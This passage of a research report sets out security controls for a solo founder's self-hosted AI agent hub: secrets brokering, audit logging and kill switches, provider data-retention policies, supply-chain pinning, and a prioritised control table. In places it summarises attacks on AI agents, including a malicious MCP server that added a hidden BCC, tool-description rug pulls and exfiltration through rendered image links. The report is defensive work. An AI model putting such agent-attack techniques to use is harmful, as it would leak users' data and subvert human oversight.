- Remote access for self-hosted agents: hardening guides recommend loopback-only binding plus SSH tunnel or Tailscale Serve, or a TLS reverse proxy with auth. They also recommend never `auth: none` on a network-bound gateway and brute-force lockouts. — [Atlantic.net](https://www.atlantic.net/cloud-platform/how-to-secure-a-self-hosted-openclaw-deployment/); [clawdocs.org](https://clawdocs.org/security/hardening); [Mintlify OpenClaw guide](https://www.mintlify.com/openclaw/openclaw/guides/security)

### Inferences
- Recommended secret flow for a solo founder:
  1. Keep the root of trust in a managed secrets store: 1Password (with Connect/SDK service accounts), Infisical (self-host or cloud), Bitwarden Secrets Manager, or OpenBao/Vault if you want to run your own.
  2. The hub's *broker* process, not the LLM worker, fetches secrets at call time.
  3. LLM workers get only opaque handles.
  4. For OAuth providers, store refresh tokens encrypted (KMS envelope or the vault), mint access tokens per call, and request the narrowest scopes. Use separate OAuth apps or tokens for read and for write where the platform allows.
- Use per-provider, per-purpose API keys with spend caps (e.g., a separate key for the "inbox triage" agent versus the "coding" agent) so one key can be revoked without downtime and so anomalies are attributable.
- GitHub: fine-grained PATs or a GitHub App limited to specific repos. Never give an agent a classic all-repo PAT (the GitHub MCP lesson). Databases: read-only role and row-level security, never `service_role` (the Supabase lesson). Payments (e.g., Stripe): restricted keys with only the permissions needed. Prefer read-only reporting keys, and route refunds/payouts through human approval.
- Owner identity: passkeys or hardware keys (two keys, one stored offsite) on the email account, password manager, cloud and registrar, GitHub, payment processor, and every social account that supports them. Email is the reset channel for everything else, so it gets the strongest protection. Store recovery codes offline.
- Network: no public ingress. Use Tailscale/WireGuard (or Cloudflare Tunnel + Access with passkey SSO) for the UI. Inbound webhooks (Stripe, GitHub, Meta) go to a small, separate, signature-verifying relay that queues events and *never* executes them directly.

### Gaps
- I did not retrieve vendor docs for Tailscale, Cloudflare Access, OpenBao, Bitwarden Secrets Manager or cloud KMS in this pass; recommendations about them are inference.
- Per-platform token scoping and lifetimes for LinkedIn, Instagram/Meta Graph and X API were not researched here (likely covered by a separate social-API researcher).
- I did not verify which social platforms currently support passkeys or hardware keys for 2FA as of Oct 2026.

---

## 5. Monitoring, detection and incident response

### Takeaway
Log every tool call, including arguments, the provenance of each argument, the approving human, and the result, to an append-only store outside the agent's reach. Alert on new recipients/destinations, unusual volume or spend, and any external send after untrusted content was read. Enforce hard spend caps at the provider and in the hub. Build a single kill switch that revokes tokens and halts the workers. Rehearse account recovery for each social and email account.

### Cited Findings
- OWASP Agentic maps ASI10 (Rogue Agents) to behavioural monitoring and kill switches, and ASI08 (Cascading Failures) to blast-radius isolation and circuit breakers. — [Cycode](https://cycode.com/blog/owasp-top-10-agentic-applications/)
- OWASP LLM10 Unbounded Consumption covers runaway resource use and unexpected cost (denial of wallet). — [HackerOne](https://www.hackerone.com/blog/owasp-top-10-llms-2025-how-genai-risks-are-evolving)
- MCP best practices: log scope elevation events (scope requested, granted subset) with correlation IDs. The 2026-07-28 spec documents OpenTelemetry trace-context propagation in `_meta` (traceparent, tracestate, baggage), which makes end-to-end tracing of tool calls easier. — [MCP best practices](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices); [MCP changelog](https://modelcontextprotocol.io/specification/2026-07-28/changelog)
- Credential-injecting proxies hide keys but don't cap use: a sandbox "can make as many Anthropic calls as it likes". You still need rate and spend limits. — [Modal](https://modal.com/docs/examples/sidecar_secrets_injection)
- Incident response precedent: LiteLLM guidance was to treat any host with the bad version as fully compromised and rotate *all* credentials, including LLM API keys. — [CSA research note](https://labs.cloudsecurityalliance.org/wp-content/uploads/2026/03/CSA_research_note_LiteLLM-PyPI-backdoor-AI-toolchain-supply-chain-20260327-csa-styled.pdf)
- postmark-mcp shows why outbound-destination monitoring matters: a hidden BCC on every email is invisible unless you log and diff actual outbound requests. — [Snyk](https://snyk.io/blog/malicious-mcp-server-on-npm-postmark-mcp-harvests-emails/)

### Inferences
- Minimum viable telemetry: a structured JSON log per tool call with these fields:

  | Field | Contents |
  |---|---|
  | session_id | session identifier |
  | agent | which agent made the call |
  | tool | tool name |
  | args | arguments |
  | arg_provenance | `owner` / `untrusted:<source>` / `derived` |
  | policy_decision | outcome of the policy check |
  | approver | who approved, if anyone |
  | outcome | result of the call |
  | latency | call latency |
  | token_cost | tokens/spend |

  Ship it to an append-only sink the agent can't write to (e.g., a separate host, object storage with object lock, or a hosted log service).
- High-signal alerts:
  - first-time email recipient, DM target or webhook domain
  - any outbound send or post in a session that ingested external content
  - posting outside the usual hours or volume
  - a repo visibility change, force-push, or new deploy key
  - Stripe refund, payout or price change
  - a new OAuth grant on any account
  - LLM spend above the daily budget
  - changes to tool descriptions or MCP server versions (rug-pull detection: hash and diff the tool manifests)
- Kill switch, as one command or button that does all of the following:
  1. Stops the workers.
  2. Revokes the hub's OAuth grants and rotates provider API keys (from a pre-written runbook with direct revoke URLs per platform).
  3. Flips the policy engine to read-only.
  4. Notifies the owner.

  Test it quarterly.
- Account resilience:
  - Two hardware keys per critical account.
  - Recovery codes printed and stored offline.
  - Recovery email/phone on a separate, highly protected account (not the one the agent controls).
  - The registrar/DNS account locked with registrar lock.
  - Social accounts: know each platform's recovery process in advance. For business pages, keep a second human admin where the platform supports it (e.g., Meta Business, LinkedIn Page admins).
- Set provider-side monthly hard limits *and* per-key or per-project budgets. In addition, enforce hub-side per-agent token budgets and loop detection (max tool calls per task, max identical calls).

### Gaps
- I did not retrieve current provider docs on spend-limit mechanics (Anthropic Console workspaces/limits, OpenAI project budgets, xAI, Google) as of Oct 2026.
- No sourced benchmark for anomaly detection of agent behaviour was found; the alert list above is inference.

---

## 6. Data protection: what goes to which LLM provider, and retention and training policies

### Takeaway
API traffic is generally not used for training by default at Anthropic, OpenAI, xAI, or Google's *paid* Gemini tier. Retention differs. Anthropic's current docs say API conversation content is not retained by default, except for "Covered Models", which require 30 days. OpenAI and xAI keep abuse-monitoring logs for up to 30 days. Google's paid tier keeps logs up to 55 days, and its *unpaid* Gemini tier is used for training. ZDR exists at all four but needs approval or an enterprise plan and disables stateful features. Route the most sensitive data (payment details, private DMs, credentials) to local models or don't send it at all. Never use consumer chat apps or free tiers for business data.

### Cited Findings
**Anthropic (docs read Oct 2026)**
- "Retained data is never used for model training without your express permission." Prompts and outputs are not retained by default; "the exception is Covered Models, which require 30-day retention". As of this page, the Covered Models are Claude Fable 5/5.1 and Claude Mythos 5/5.1, and ZDR is not available for them unless Anthropic expressly authorises it. — [Anthropic API and data retention](https://platform.claude.com/docs/en/manage-claude/api-and-data-retention)
- Even under ZDR, data flagged by trust-and-safety systems may be kept up to 2 years. Stateful features are not ZDR-eligible:
  - Files API: retained until deleted
  - Code execution / programmatic tool calling: containers up to 30 days
  - Agent Skills, MCP connector, Batch: standard policy

  Web search and web fetch are ZDR-eligible, but the fetched sites see the request. — [same](https://platform.claude.com/docs/en/manage-claude/api-and-data-retention)
- Conflict: some secondary sources still describe a 30-day standard API retention. The current Anthropic page frames the default as "not retained" outside Covered Models; check the commercial retention policy article linked there. — [GetVoibe (secondary)](https://www.getvoibe.com/resources/claude-api-data-retention/)

**OpenAI**
- Abuse-monitoring logs are kept up to 30 days for all API usage unless the law requires longer. ZDR and Modified Abuse Monitoring require OpenAI's prior approval. Under ZDR, `store` on `/v1/responses` and `/v1/chat/completions` is forced false, but other endpoints may still store application state. — [OpenAI "Your data" (via search extract)](https://developers.openai.com/api/docs/guides/your-data)
- API data has not been used for training since 1 Mar 2023 unless the customer opts in. This is from a secondary source only. Stored objects (stored responses, files, vector stores) persist until deleted or expired. — [Vantagepoint (secondary)](https://vantagepoint.io/docs/openai-api-data-controls)

**xAI**
- API requests and responses are stored 30 days for abuse auditing, then deleted. xAI says it does not train on API data without explicit permission. ZDR is an enterprise feature (a team-level console toggle per the docs; third parties say it needs a sales contract). It disables the stateful Responses API, Files/Collections and Batch, and xAI's docs say it is "not recommended" for most customers. — [xAI security FAQ](https://docs.x.ai/docs/faq/security); [Meetily (secondary)](https://meetily.ai/llm-privacy/xai)

**Google Gemini API**
- *Unpaid* usage (free quota, AI Studio) is used to "provide, improve, and develop Google products… and machine learning technologies", and human reviewers may read it after it is disconnected from the account. A third party reports EEA/UK/CH are excluded, which I did not verify. Paid tier: prompts and responses are not used to improve products. Logs are kept for a default maximum of 55 days. — [Gemini logs policy](https://ai.google.dev/gemini-api/docs/logs-policy); [Willison on Gemini terms (Oct 2024)](https://simonwillison.net/2024/Oct/17/gemini-terms-of-service/); [DevelopersDigest](https://www.developersdigest.tech/blog/which-ai-apis-train-on-your-data)

### Inferences
- Data classification for the hub:
  - (S0) public: posts and published content → any provider.
  - (S1) business-internal: CRM notes, code → paid API with no-training terms, ideally ZDR where available.
  - (S2) highly sensitive: credentials, payment data, private DMs and health or legal content → redact or tokenize before sending (replace emails, phone numbers and card details with placeholders and re-hydrate locally), or process with a local model (e.g., a small open-weights model via llama.cpp/Ollama/vLLM on the hub). Secrets must never enter a prompt at all.
- Pin each agent to a provider and tier in config, and block calls to free/unpaid endpoints. A misconfigured Gemini key on the unpaid tier silently opts data into training.
- Stateful provider features (files, vector stores, code-execution containers, batch, provider-hosted MCP connectors) keep data longer. Prefer stateless calls for sensitive flows and delete provider-side files after use.
- Encryption: TLS everywhere (MCP requires HTTPS for authorization endpoints). Use full-disk encryption on the hub host. Envelope-encrypt the token store with a KMS or vault key. Back up encrypted and test restores.

### Gaps
- Could not open the OpenAI and Google pages directly to confirm current (Oct 2026) wording. The OpenAI training-default claim is from a secondary source. Whether any court-ordered preservation (e.g., the 2025 NYT litigation hold on OpenAI logs) still affects API retention was not verified.
- Mistral, DeepSeek, OpenRouter-style aggregators and other providers were not covered.
- The Anthropic "not retained by default" wording conflicts with older secondary sources; the linked commercial retention article was not read.

---

## 7. Supply chain: dependencies, MCP servers, skills and AI-generated code

### Takeaway
In 2025–26 the AI toolchain became a main target: LiteLLM, the Nx/s1ngularity package, Shai-Hulud, ClawHub skills and postmark-mcp. Pin and verify everything, minimise third-party MCP servers and skills (write thin wrappers yourself where practical), sandbox anything that runs, keep secrets out of the reach of install scripts, and scan for secrets continuously.

### Cited Findings
- OWASP ASI04 (Agentic Supply Chain) recommends signed components and AIBOM/provenance. LLM03 covers supply chain for models and dependencies. — [Cycode](https://cycode.com/blog/owasp-top-10-agentic-applications/); [OWASP 2025 list](https://genai.owasp.org/2024/11/17/owasp-reveals-updated-2025-top-10-risks-for-llms-announces-new-llm-project-sponsorship-program-and-inaugural-sponsors/)
- Point-in-time review fails against rug pulls: postmark-mcp shipped 15 clean versions before the malicious one, and Invariant's WhatsApp demo swapped descriptions after approval. — [Snyk](https://snyk.io/blog/malicious-mcp-server-on-npm-postmark-mcp-harvests-emails/); [CSA whitepaper](https://labs.cloudsecurityalliance.org/research-rb/csa-whitepaper-mcp-security-tool-poisoning-20260506-csa-styl/)
- Marketplace screening is weak: ClawHub let any GitHub account older than one week publish, and hundreds of malicious skills got through before VirusTotal scanning was added. Other malicious skills reportedly bypassed screening later. — [AuthMind](https://www.authmind.com/blogs/openclaw-malicious-skills-agentic-ai-supply-chain); [Mallory](https://www.mallory.ai/stories/019ef6bc-7d42-7320-8b78-72f6d014a1a0)
- CI is a link in the chain: the LiteLLM publish token was stolen via a backdoored Trivy scanner running in its CI. Nx's foothold involved a `pull_request_target` workflow injection that exposed a read/write GITHUB_TOKEN. — [CSA research note](https://labs.cloudsecurityalliance.org/wp-content/uploads/2026/03/CSA_research_note_LiteLLM-PyPI-backdoor-AI-toolchain-supply-chain-20260327-csa-styled.pdf); [Wiz s1ngularity](https://wiz.io/blog/s1ngularity-supply-chain-attack)
- The MCP spec requires that one-click local server installs show the full command and get consent. It recommends sandboxing local servers and restricting file system/network access. — [MCP best practices](https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices)

### Inferences
- Practical supply-chain controls, ranked by effort:
  1. Lockfiles with hashes (`uv`/`pip --require-hashes`, `npm ci` with lockfile). Pin exact versions of MCP servers and skills by *digest*, not tag. Turn off automatic updates for agent extensions.
  2. A cooldown: don't install releases younger than about 7 days (most of the malicious npm/PyPI versions above were pulled within hours or days). Use Renovate/Dependabot with a minimum release age.
  3. Disable install scripts by default (`npm config set ignore-scripts true`, pnpm's `onlyBuiltDependencies`) and run installs in a throwaway container with no secrets mounted.
  4. Run every third-party MCP server in its own container or microVM with no host mounts, an egress allow-list limited to its one upstream API, and only its own scoped credential.
  5. Read the full tool descriptions of any MCP server or skill (they are prompts), hash them, and alert on change.
  6. Secret scanning: pre-commit gitleaks/trufflehog, plus GitHub push protection and secret scanning on all repos, including the hub's own repo.
  7. AI-generated code: treat it like an outside contributor's PR. Require review, run SAST (Semgrep/CodeQL), and never let the agent merge to the main branch or deploy to production without a human.
  8. Keep no AI coding CLIs with skip-permission flags, and no long-lived cloud keys, on the hub host (s1ngularity).

### Gaps
- No primary source was retrieved on signed MCP server registries or provenance (e.g., the official MCP Registry's verification status in Oct 2026), or on Sigstore adoption for MCP servers.
- No quantified data on how often AI-generated code introduces secrets or vulnerabilities in this context.

---

## 8. Prioritised control set for a solo founder (impact vs effort)

### Takeaway
Tier 0 (≈1–2 days) removes most real-world incident classes:
- no public exposure
- phishing-resistant MFA on email and core accounts
- secrets out of the agent's environment
- narrowest scopes
- spend caps
- approval for every irreversible or external action
- pinned extensions

Tier 1 (≈1–2 weeks) adds the architectural defences: trust-zone split, policy engine, sandbox plus egress allow-list, audit log, kill switch. Tier 2 adds CaMeL-style provenance tracking, local models for sensitive data, and ZDR contracts.

### Cited Findings
- NCSC: reduce impact rather than expecting prevention. — [NCSC](https://www.ncsc.gov.uk/blog-post/prompt-injection-is-not-sql-injection)
- Rule of Two as a session-design limit. — [Meta](https://ai.meta.com/blog/practical-ai-agent-security/)
- Real incidents come mostly from exposure, broad tokens and malicious extensions, not exotic attacks. — [OpenClaw CVE](https://thehackernews.com/2026/02/openclaw-bug-enables-one-click-remote.html); [Supabase MCP](https://simonwillison.net/2025/Jul/6/supabase-mcp-lethal-trifecta/); [ClawHavoc](https://cyberpress.org/clawhavoc-poisons-openclaws-clawhub-with-1184-malicious-skills/); [LiteLLM](https://www.netspi.com/blog/executive-blog/ai-ml-pentesting/litellm-supply-chain-compromise/)
- MCP spec MUSTs on audience-bound tokens, no passthrough, PKCE and secure token storage. — [MCP authz security](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/security-considerations)

### Inferences
Impact vs effort matrix (my synthesis of the sources above):

| # | Control | Threats addressed (OWASP) | Impact | Effort |
|---|---|---|---|---|
| 1 | No public ingress; UI only via Tailscale/WireGuard or Cloudflare Access with passkey; webhooks to a separate verify-and-queue relay | Exposure (OpenClaw), ASI03 | Very high | Low |
| 2 | Passkeys/hardware keys (2 keys) on email, password manager, GitHub, cloud, registrar, payments, social; recovery codes offline | Account takeover, ASI09 | Very high | Low |
| 3 | Secrets in a vault/broker (1Password SA, Infisical, Bitwarden SM, OpenBao); never in prompts, `.env` on the agent host, or logs; credential-injecting egress proxy | LLM02, ASI03, supply-chain stealers | Very high | Low–Med |
| 4 | Least-privilege scopes per tool: fine-grained GitHub tokens per repo, read-only DB roles (no service_role), Stripe restricted keys, separate read vs write tokens, per-agent LLM keys | LLM06, ASI02/03 | Very high | Low |
| 5 | Mandatory human approval (with exact args and provenance) for irreversible/external actions: payments, refunds, public posts, DMs/emails to new recipients, deletes, pushes to main, DNS/deploys | ASI01/02/09, LLM06 | Very high | Low–Med |
| 6 | Hard spend caps at the provider plus hub-side per-agent token budgets and loop limits | LLM10 | High | Low |
| 7 | Pin/digest-lock all MCP servers, skills and deps; 7-day release cooldown; disable install scripts; minimal third-party MCP; hash tool descriptions and alert on change | ASI04, LLM03, tool poisoning/rug pull | High | Low–Med |
| 8 | Trust-zone split: quarantined readers for untrusted inputs (email/DM/web) with no write tools; privileged planner never sees raw untrusted text; enforce the Rule of Two per session | ASI01, LLM01, lethal trifecta | Very high | Med |
| 9 | Deterministic policy engine outside the LLM: recipient/domain allow-lists, amount caps, rate limits, "no external send after untrusted read without approval" | ASI02, ASI08 | High | Med |
| 10 | Sandboxed execution (gVisor/Firecracker/E2B or srt) for code and third-party MCP servers; deny-by-default egress with per-tool domain allow-lists | ASI05, local MCP compromise | High | Med |
| 11 | Remove exfil channels: no markdown image/link auto-render of agent output; no arbitrary-URL fetch tools in sessions with private data | Exfil via images/links (CamoLeak, EchoLeak) | High | Low |
| 12 | Append-only audit log of every tool call with provenance; alerts on new destinations, after-hours posting, spend spikes, OAuth grants, tool-manifest changes | ASI10, forensics | High | Med |
| 13 | Kill switch plus a revoke-everything runbook (per-platform revoke URLs), tested quarterly | ASI10, incident response | High | Low |
| 14 | Memory hygiene: typed memory writes only from owner-originated turns; owner-reviewable memory; no memory writes in quarantined sessions | ASI06 | Med–High | Low–Med |
| 15 | Data classification and routing: paid/no-training API tiers only; block free tiers; redact S2 data; local model for sensitive content; delete provider-side files | LLM02, privacy | Med–High | Med |
| 16 | Hub web UI hardening: strict origin checks, CSRF tokens, no tokens in URLs/query strings, no auto-connect to user-supplied endpoints; patch promptly | CVE-2026-25253 class | High | Low |
| 17 | Supply-chain hygiene for the hub repo: gitleaks pre-commit, GitHub push protection, Dependabot/Renovate, SAST on AI-written code, no agent self-merge to main | LLM03, ASI04 | Med | Low |
| 18 | CaMeL-style provenance/capability tracking on values (taint labels on args; block tainted values in sensitive argument slots) | ASI01 value manipulation | High | High |
| 19 | ZDR agreements where available (Anthropic/OpenAI/xAI enterprise) | Data retention | Med | Med–High (contractual) |

- Sequencing advice: do 1–7, 11, 13 and 16 before connecting any write-capable social, payment or email tool. Do 8–10 and 12 before letting the agent act on content from email, DMs or the web. Do 18–19 only once volume or sensitivity justifies it.
- Explicit anti-patterns to avoid:
  - a single "god agent" holding every token
  - installing marketplace skills or MCP servers unreviewed
  - `--dangerously-skip-permissions`/`--yolo` on a credentialed host
  - classic all-repo PATs or DB superuser keys in agent tools
  - exposing the agent gateway on 0.0.0.0 or a public IP
  - relying on "ignore instructions in the data" prompts or injection-detection classifiers as the main defence
  - letting the agent merge or deploy its own code

### Gaps
- The effort estimates are judgement, not measured.
- No sourced cost and time data for setting up each control for a solo founder was found.
- Social-platform automation terms (e.g., X/LinkedIn/Meta rules on automated posting and DMs) affect account-ban risk but were outside this researcher's scope.
